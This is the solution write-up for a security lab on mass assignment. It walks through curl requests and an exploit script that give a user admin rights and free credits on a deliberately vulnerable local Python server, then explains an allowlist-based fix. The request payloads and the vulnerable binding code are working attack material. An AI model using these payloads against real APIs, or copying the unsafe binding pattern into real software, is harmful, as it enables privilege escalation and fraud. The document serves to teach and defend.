# Solution — Lab 09.4 Mass assignment: `is_admin` from the request body

> **Spoiler warning.** This is the full answer. Try the hint in [LAB.md](LAB.md) first.
> **Time to follow along:** 20–30 minutes.
> **Where to run it:** any terminal with Python 3 and `curl` (Linux, macOS, or `make lab-shell`). All commands run from
> `cd modules/09-authn-authz/labs/mass-assignment`. Standard library only.

---

## 1. The bug in one paragraph

`vulnerable/server.py` builds the user record by copying the request JSON into it. On signup (`do_POST`):

```python
user = {"is_admin": False, "credits": 0, "email_verified": False}
user.update(data)                                   # BUG: client controls every field
```

and on profile update (`do_PATCH`):

```python
for k, v in data.items():                           # BUG: same thing, on update
    if k != "username":
        u[k] = v
```

The defaults are written *first* and the client's JSON *overwrites* them, so a client that adds `"is_admin": true` gets it. The UI never shows that field, but the server doesn't care what the UI shows; it binds whatever keys arrive. This is **mass assignment** (CWE-915), part of OWASP API3:2023 *Broken Object Property Level Authorization* (BOPLA).

## 2. Background you need

Authorization has three levels (module README, [section 8](../../README.md#8-broken-object--function--and-property-level-authorization)):

| Level | Question | Lab |
|---|---|---|
| Object | May alice read invoice 1003? | 09.2 |
| Function | May alice call the admin endpoint at all? | — |
| **Property** | May alice *set* `is_admin` (or *see* `password_hash`)? | **this lab** |

Mass assignment happens whenever a framework or hand-written code "binds" request data directly to a storage model: Rails `User.new(params[:user])`, Django `ModelForm` with `fields = "__all__"`, Express `Object.assign(user, req.body)`, Mongoose `findByIdAndUpdate(id, req.body)`. The fix is a separate **input schema** (a DTO, Data Transfer Object) per operation that lists exactly which fields that operation may write.

```
 request JSON              vulnerable server                   user record
 {username, password,  ──► user.update(data) ───────────────►  is_admin = true   (client-chosen!)
  email, is_admin:true}

 request JSON              patched server
 {username, password,  ──► validate(body, SIGNUP_FIELDS)
  email, is_admin:true}       unknown: is_admin  ──► 400
```

## 3. Step-by-step walkthrough

### Step 1 — Start the vulnerable server

```bash
# dir: modules/09-authn-authz/labs/mass-assignment
python3 vulnerable/server.py 19094 &
PID=$!
```

No output. Users and tokens live in memory and vanish when the server stops.

### Step 2 — Sign up normally and read `/me` (LAB step 1)

```bash
T=$(curl -s localhost:19094/signup -d '{"username":"dave","password":"pw","email":"d@x"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')
curl -s localhost:19094/me -H "Authorization: Bearer $T"; echo
curl -s -w ' %{http_code}\n' localhost:19094/admin -H "Authorization: Bearer $T"
```

```
{"is_admin": false, "credits": 0, "email_verified": false, "username": "dave", "email": "d@x"}
{"error": "admins only"} 403
```

**What it means:** the response dumps the whole storage record (minus the password). Now you know the server-side field names: `is_admin`, `credits`, `email_verified`. This is the *excessive data exposure* half of BOPLA, and it's the reconnaissance step for the *mass assignment* half. Real APIs leak field names the same way (and in JavaScript bundles, OpenAPI docs, GraphQL introspection).

### Step 3 — Become admin at signup (LAB step 2, part 1)

```bash
curl -s localhost:19094/signup -d '{"username":"eve","password":"pw","email":"e@x","is_admin":true}'; echo
```

```
{"token": "JzrlxHajr0HNPXuk9socMg", "user": {"is_admin": true, "credits": 0, "email_verified": false, "username": "eve", "email": "e@x"}}
```

`is_admin` is now `true`. Use that token on `/admin`:

```bash
E=$(curl -s localhost:19094/signup -d '{"username":"eve2","password":"pw","email":"e@x","is_admin":true}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')
curl -s -w ' %{http_code}\n' localhost:19094/admin -H "Authorization: Bearer $E"
```

```
{"secret": "FLAG{bind_only_what_you_mean}"} 200
```

Under the hood, in `do_POST`:

```
user = {"is_admin": False, "credits": 0, "email_verified": False}     # defaults
user.update({"username":"eve2", "password":"pw", "email":"e@x", "is_admin": True})
       -> {"is_admin": True, ...}                                      # the client's value wins
```

### Step 4 — Become admin via profile update (LAB step 2, part 2)

dave is a normal user from step 2. Patch his profile with server-owned fields:

```bash
curl -s -X PATCH localhost:19094/me -H "Authorization: Bearer $T" -d '{"is_admin":true,"credits":1000000,"email_verified":true}'; echo
curl -s -w ' %{http_code}\n' localhost:19094/admin -H "Authorization: Bearer $T"
```

```
{"is_admin": true, "credits": 1000000, "email_verified": true, "username": "dave", "email": "d@x"}
{"secret": "FLAG{bind_only_what_you_mean}"} 200
```

**What it means:** the update loop skips only `username`. A denylist of one field; every other field is writable, including a million free credits and a "verified" email that was never verified.

A detail worth noticing: the `/admin` check is strict (`is not True`), so sending the wrong *type* doesn't work:

```bash
curl -s -X PATCH localhost:19094/me -H "Authorization: Bearer $T" -d '{"is_admin":"yes"}'; echo
curl -s -w ' %{http_code}\n' localhost:19094/admin -H "Authorization: Bearer $T"
```

```
{"is_admin": "yes", "credits": 1000000, "email_verified": true, "username": "dave", "email": "d@x"}
{"error": "admins only"} 403
```

The server happily *stored* a string in a boolean field (no type validation), but the strict comparison saved it this time. With a looser check like `if u.get("is_admin"):`, `"yes"` would have worked too.

### Step 5 — Run the exploit and stop the server

```bash
python3 exploit/exploit.py 19094; echo "exit code: $?"
kill $PID
```

```
[*] signup with is_admin=true -> 201 {'token': 'AE49pGzXeINLzydT4dMiMg', 'user': {'is_admin': True, 'credits': 0, 'email_verified': False, 'username': 'evedfec63', 'email': 'e@x'}}
[*] PATCH /me with server-owned fields -> 200 {'is_admin': True, 'credits': 1000000, 'email_verified': True, 'username': 'evedfec63', 'email': 'e@x'}
[*] GET /admin -> 200 {'secret': 'FLAG{bind_only_what_you_mean}'}
EXPLOIT SUCCEEDED
exit code: 0
```

### Step 6 — Try the same against the patched server (LAB step 3)

```bash
python3 patched/server.py 19094 &
PID=$!
curl -s -w ' %{http_code}\n' localhost:19094/signup -d '{"username":"eve","password":"pw","email":"e@x","is_admin":true}'
T=$(curl -s localhost:19094/signup -d '{"username":"dave","password":"pw","email":"d@x"}' | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')
curl -s -w ' %{http_code}\n' -X PATCH localhost:19094/me -H "Authorization: Bearer $T" -d '{"is_admin":true,"credits":1000000,"email_verified":true}'
curl -s -w ' %{http_code}\n' -X PATCH localhost:19094/me -H "Authorization: Bearer $T" -d '{"display_name":"Dave"}'
curl -s -w ' %{http_code}\n' -X PATCH localhost:19094/me -H "Authorization: Bearer $T" -d '{"display_name":42}'
curl -s -w ' %{http_code}\n' localhost:19094/signup -d '{"username":"x","password":"pw"}'
curl -s -w ' %{http_code}\n' localhost:19094/signup -d '{"username":"   ","password":"pw","email":"s@x"}'
```

```
{"error": "unknown fields: ['is_admin']"} 400
{"error": "unknown fields: ['credits', 'email_verified', 'is_admin']"} 400
{"username": "dave", "email": "d@x", "is_admin": false, "credits": 0, "email_verified": false, "display_name": "Dave"} 200
{"error": "invalid display_name"} 400
{"error": "missing: ['email']"} 400
{"error": "username must not be empty"} 400
```

**What it means:**
- Unknown fields → 400 with the field names. The whole request is rejected; nothing is partially applied.
- A legitimate edit (`display_name`) still works.
- Wrong types (`42` instead of a string) and missing required fields are rejected too.
- An empty or whitespace-only `username` is rejected: it is a `str`, so the type check alone would let it through, and the handler checks `.strip()` separately.

**Reject or silently drop? (LAB step 3 discussion.)** Rejecting makes probing loud (you can log and alert on it) and surfaces client bugs early (a typo like `dispaly_name` fails instead of silently doing nothing). Dropping is friendlier to old clients that send extra fields and hides your field names from attackers. This lab rejects; many public APIs drop and log. Either is safe as long as unknown fields never reach the record.

```bash
python3 exploit/exploit.py 19094; echo "exit code: $?"
python3 exploit/exploit.py 19094 --legit; echo "exit code: $?"
kill $PID
```

```
[*] signup with is_admin=true -> 400 {'error': "unknown fields: ['is_admin']"}
[*] PATCH /me with server-owned fields -> 400 {'error': "unknown fields: ['credits', 'email_verified', 'is_admin']"}
[*] GET /admin -> 403 {'error': 'admins only'}
EXPLOIT FAILED
exit code: 1
signup 201, patch 200 -> {'username': 'evebca63f', 'email': 'e@x', 'is_admin': False, 'credits': 0, 'email_verified': False, 'display_name': 'Eve'}
signup with empty / whitespace username -> [400, 400]
exit code: 0
```

## 4. The exploit, explained line by line

From `exploit/exploit.py`:

```python
name = "eve" + secrets.token_hex(3)
```
A random username so repeated runs against the same server don't collide with "bad username".

```python
st, r = call(port, "POST", "/signup", {"username": name, "password": "pw", "email": "e@x", "is_admin": True})
tok = r.get("token")
if not tok:  # fall back to a clean signup and try the update path
    st, r = call(port, "POST", "/signup", {"username": name, "password": "pw", "email": "e@x"})
    tok = r.get("token")
```
Attack path 1: smuggle `is_admin` into signup. If the server rejects it (patched), sign up cleanly so we still have a token to try path 2. Against the patched server the clean signup succeeds, which is why the exploit can go on to test `PATCH`.

```python
st, r = call(port, "PATCH", "/me", {"is_admin": True, "credits": 1_000_000, "email_verified": True}, tok)
```
Attack path 2: set server-owned fields through the self-service update endpoint. Many apps protect signup and forget update, or vice versa, so a real tester always tries both.

```python
st, r = call(port, "GET", "/admin", token=tok)
if st == 200 and "FLAG" in r.get("secret", ""):
    print("EXPLOIT SUCCEEDED")
```
The proof: the admin-only endpoint returns its secret.

## 5. The fix, explained

```diff
+SIGNUP_FIELDS = {"username": str, "password": str, "email": str}
+PROFILE_FIELDS = {"email": str, "display_name": str}
+
+def validate(body, schema, required=()):
+    if not isinstance(body, dict):
+        return None, "body must be an object"
+    unknown = set(body) - set(schema)
+    if unknown:
+        return None, f"unknown fields: {sorted(unknown)}"
+    for k, v in body.items():
+        if not isinstance(v, schema[k]) or len(v) > 200:
+            return None, f"invalid {k}"
+    missing = [k for k in required if k not in body]
+    if missing:
+        return None, f"missing: {missing}"
+    return body, None

 # do_POST /signup
-        data = self.body() or {}
-        user = {"is_admin": False, "credits": 0, "email_verified": False}
-        user.update(data)                                   # BUG: client controls every field
-        if not user.get("username") or user["username"] in USERS:
+        data, err = validate(self.body(), SIGNUP_FIELDS, required=("username", "password", "email"))
+        if err:
+            return self.send(400, {"error": err})
+        if not data["username"].strip():                       # "" and "   " are not usernames
+            return self.send(400, {"error": "username must not be empty"})
+        user = {"username": data["username"], "password": data["password"], "email": data["email"],
+                "is_admin": False, "credits": 0, "email_verified": False}   # server-owned fields set here only
+        if user["username"] in USERS:

 # do_PATCH /me
-        data = self.body() or {}
-        for k, v in data.items():                           # BUG: same thing, on update
-            if k != "username":
-                u[k] = v
+        data, err = validate(self.body(), PROFILE_FIELDS)
+        if err:
+            return self.send(400, {"error": err})
+        u.update(data)                                      # only allowlisted keys can be present
```

Why each change closes the hole:

1. **Allowlist per operation.** Signup may write `username/password/email`; profile update may write `email/display_name`. Each operation has its own list, because "what can a user set" depends on the action (you set `username` once, never again).
2. **Unknown fields are rejected, not ignored.** `set(body) - set(schema)` catches `is_admin`, `credits`, typos, and any column added to the model next year. The storage model can grow without silently becoming writable, which is the deep fix: **writable fields are decided in code, separately from storage**.
3. **Server-owned fields are assigned only by server logic.** In signup the record is built field by field, and `is_admin/credits/email_verified` are literals, never read from the request.
4. **Type and length checks.** `"is_admin": "yes"` style type confusion and huge values are rejected, and an empty or whitespace-only `username` gets a 400 (the old code's `not user.get("username")` check is kept, tightened with `.strip()`).
5. **Allowlist, not denylist.** The old PATCH used a denylist (`k != "username"`), which fails open for every field you forgot.

**What it still does NOT cover:**
- **Value-level authorization.** If a field is writable but only for some values (`role` editable by admins only, `org_id` must be one of *your* orgs), you need per-field checks, not just a list.
- **Nested objects.** `{"profile": {"is_admin": true}}` needs a schema at every level.
- **Side effects of allowed fields.** Changing `email` should probably reset `email_verified` and require re-verification; the patch doesn't do that.
- **Response filtering.** `/me` still serializes the storage record (minus `password`). A separate *output* DTO would stop internal fields leaking and make recon harder (stretch goal 2).
- **Username format.** The patch rejects empty and whitespace-only usernames, but nothing else: real validators also enforce a character set, a minimum length and Unicode normalization (so `admin` and `ａｄｍｉｎ` can't both exist).

## 6. Verify

```bash
# dir: modules/09-authn-authz/labs/mass-assignment
bash test.sh
```

Real output:

```
== exploit vs vulnerable ==
[*] signup with is_admin=true -> 201 {'token': 'qA6QBdwc8pT1B4tLKoYFsg', 'user': {'is_admin': True, 'credits': 0, 'email_verified': False, 'username': 'eve11d2dc', 'email': 'e@x'}}
[*] PATCH /me with server-owned fields -> 200 {'is_admin': True, 'credits': 1000000, 'email_verified': True, 'username': 'eve11d2dc', 'email': 'e@x'}
[*] GET /admin -> 200 {'secret': 'FLAG{bind_only_what_you_mean}'}
EXPLOIT SUCCEEDED
== exploit vs patched ==
[*] signup with is_admin=true -> 400 {'error': "unknown fields: ['is_admin']"}
[*] PATCH /me with server-owned fields -> 400 {'error': "unknown fields: ['credits', 'email_verified', 'is_admin']"}
[*] GET /admin -> 403 {'error': 'admins only'}
EXPLOIT FAILED
== functional check vs patched ==
signup 201, patch 200 -> {'username': 'evebc3dde', 'email': 'e@x', 'is_admin': False, 'credits': 0, 'email_verified': False, 'display_name': 'Eve'}
signup with empty / whitespace username -> [400, 400]
PASS: exploit succeeds on vulnerable, fails on patched
```

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `{"error": "bad username"}` on signup | That username already exists in this server run. | Pick a new name, or restart the server (state is in memory). |
| `{"error": "login required"}` | `$T` is empty, or you restarted the server (tokens are lost on restart). | Sign up again and re-capture the token. |
| `"is_admin": "true"` stored but `/admin` still 403 | You sent the *string* `"true"`, not the JSON boolean `true`. | Use `"is_admin":true` without quotes around `true`. |
| Patched server returns `body must be an object` | Invalid JSON (often shell quoting) or a JSON array. | Wrap the whole JSON in single quotes in the shell; check it with `python3 -m json.tool`. |
| Your own patch blocks `display_name` updates (`--legit` fails) | Profile schema missing `display_name`, or you reused the signup schema for PATCH. | Use a separate `PROFILE_FIELDS = {"email": str, "display_name": str}`. |
| `Address already in use` | An earlier server is still on 19094. | `kill $PID` or find it with `ps aux \| grep server.py`. |

## 8. Check your understanding

1. Why does the order `defaults; user.update(request)` make the bug worse than `user.update(request); defaults`?
<details><summary>Answer</summary>
In the vulnerable order the request overwrites the defaults, so the client wins for every server-owned field. Reversing the order would protect only the fields that happen to have defaults; any other sensitive field would still be client-writable. Neither is a fix; the fix is never letting unlisted keys in at all.
</details>

2. The old PATCH handler skipped `username`. Why is that approach (a denylist) fragile?
<details><summary>Answer</summary>
It fails open. Every field not on the list, including fields added in future migrations, is writable by default. An allowlist fails closed: a new column is unwritable until someone deliberately adds it to an operation's schema.
</details>

3. How did `/me` help the attacker, and what change would remove that help?
<details><summary>Answer</summary>
It serialized the storage record, revealing the names `is_admin`, `credits`, `email_verified`. A response DTO that lists exactly which fields to return (`username`, `email`, `display_name`) would hide internal fields. That's defence in depth, not the fix: field names also leak through docs, JS bundles and guessing.
</details>

4. An admin endpoint must be able to set `is_admin`. How do you keep the same validation code?
<details><summary>Answer</summary>
Pick the schema by operation *and* caller role, for example `ADMIN_USER_UPDATE = {"is_admin": bool, "email": str}` used only on an admin-only route that checks the caller's role. The self-service `/me` route keeps the smaller schema. Schemas are per operation, not per model.
</details>

5. What would you log or alert on to catch mass-assignment probing in production?
<details><summary>Answer</summary>
Log every rejected unknown field with the user id and route; any self-service request carrying `is_admin`, `role`, `credits` or similar is a probe. Also alert on data changes: `is_admin` flipping to true outside the admin workflow (join with the audit log).
</details>
